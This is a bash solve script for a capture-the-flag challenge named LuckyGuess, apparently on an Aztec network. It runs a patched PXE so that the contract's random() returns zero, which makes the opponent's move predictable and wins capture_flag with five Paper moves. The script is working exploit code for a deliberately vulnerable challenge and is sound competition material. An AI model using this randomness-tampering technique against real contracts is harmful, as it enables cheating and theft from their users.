#!/usr/bin/env bash
# CTF Solve: LuckyGuess - exploit random() oracle vulnerability
# With patched PXE: random() returns Fr(0), so cat_move=0 (Rock), Paper wins
set -euo pipefail

ROOT_DIR="/home/ryan/Downloads/ctf/ctf-wonderland-2026"
LUCKY_DIR="${ROOT_DIR}/unsolved/lucky_guess-fe0f55a8-580c-43b9-bdad-06b6c9a210d1"

SECRET_KEY="${LUCKY_GUESS_SECRET_KEY:?set LUCKY_GUESS_SECRET_KEY}"
FPC_ADDR="${LUCKY_GUESS_FPC_ADDR:?set LUCKY_GUESS_FPC_ADDR}"
FPC_SALT="${LUCKY_GUESS_FPC_SALT:?set LUCKY_GUESS_FPC_SALT}"
FLAG_EMITTER="${LUCKY_GUESS_FLAG_EMITTER:?set LUCKY_GUESS_FLAG_EMITTER}"
NODE_URL="${LUCKY_GUESS_NODE_URL:-http://localhost:8080}"
WALLET_DATA="/tmp/ctf-wallet-$$"
mkdir -p "${WALLET_DATA}"

docker run --rm \
  -v "${LUCKY_DIR}/lucky_guess/target:/artifacts:ro" \
  -v "${WALLET_DATA}:/tmp/wallet" \
  -e AZTEC_NODE_URL="${NODE_URL}" \
  -e SECRET_KEY="${SECRET_KEY}" \
  --entrypoint=bash \
  aztec-ctf-patched:4.2.0-nightly.20260401 \
  -c "
set -euo pipefail

# ---- Setup inquirer stub ----
mkdir -p /usr/src/yarn-project/cli-wallet/node_modules/inquirer
echo '{\"type\":\"module\",\"exports\":{\"import\":\"./index.js\"}}' \
    > /usr/src/yarn-project/cli-wallet/node_modules/inquirer/package.json
echo 'export default { prompt: async () => ({}) };' \
    > /usr/src/yarn-project/cli-wallet/node_modules/inquirer/index.js

WALLET='node /usr/src/yarn-project/cli-wallet/dest/bin/index.js -d /tmp/wallet -n ${NODE_URL}'
PAYMENT='method=fpc-sponsored,fpc=${FPC_ADDR}'
# Use the raw (transpiled) SponsoredFPC artifact from noir-contracts.js
# (NOT SponsoredFPCContract.artifact which strips Buffer types on JSON serialization)
cp /usr/src/yarn-project/noir-contracts.js/artifacts/sponsored_fpc_contract-SponsoredFPC.json /tmp/SponsoredFPC.json
echo '[*] SponsoredFPC artifact ready'

echo '============================================================'
echo '[0/4] Registering FPC contract in PXE'
echo '============================================================'
\$WALLET register-contract '${FPC_ADDR}' /tmp/SponsoredFPC.json \
    --salt '${FPC_SALT}' || echo '[warn] FPC already registered'

echo '============================================================'
echo '[1/4] Creating / registering account (salt=0)'
echo '============================================================'
ACCOUNT='0x1826b7e9c46cb312583c79a4ffd56591d4da1874c75ec4c8c9e7e9a9fbb1fe19'
# Try full create-account (will scan historical blocks for signing key note)
# Might fail with 'Existing nullifier' if already deployed - that's OK
\$WALLET create-account \
    --secret-key '${SECRET_KEY}' \
    --salt 0x0 \
    --alias main \
    --payment \"\$PAYMENT\" \
    --json 2>&1 || echo '[warn] Account create failed (likely already deployed)'

echo ''
echo '============================================================'
echo '[2/4] Deploying LuckyGuess with FlagEmitter=${FLAG_EMITTER}'
echo '============================================================'
\$WALLET deploy /artifacts/lucky_guess-LuckyGuess.json \
    --from \"\$ACCOUNT\" \
    --args '${FLAG_EMITTER}' \
    --payment \"\$PAYMENT\" \
    --json 2>&1 | tee /tmp/deploy_out.json || true
LUCKY_ADDR=\$(python3 -c \"
import sys,json
for line in open('/tmp/deploy_out.json'):
    line=line.strip()
    if line.startswith('{'):
        try:
            d=json.loads(line)
            addr = d.get('address','')
            if addr: print(addr); break
        except: pass
\" 2>/dev/null || true)
echo \"LuckyGuess deployed at: \$LUCKY_ADDR\"

echo ''
echo '============================================================'
echo '[3/4] Calling capture_flag([1,1,1,1,1]) - Paper beats Rock'
echo '============================================================'
# With patched PXE: fate=0 => cat_move=0 (Rock) => Paper (1) wins: (1+3-0)%3=1
\$WALLET send capture_flag \
    --contract-address \"\$LUCKY_ADDR\" \
    --contract-artifact /artifacts/lucky_guess-LuckyGuess.json \
    --from \"\$ACCOUNT\" \
    --args 1 1 1 1 1 \
    --payment \"\$PAYMENT\" \
    --json || true

echo ''
echo '============================================================'
echo '[+] Done! Check the transaction logs / events for the flag.'
echo '============================================================'
"
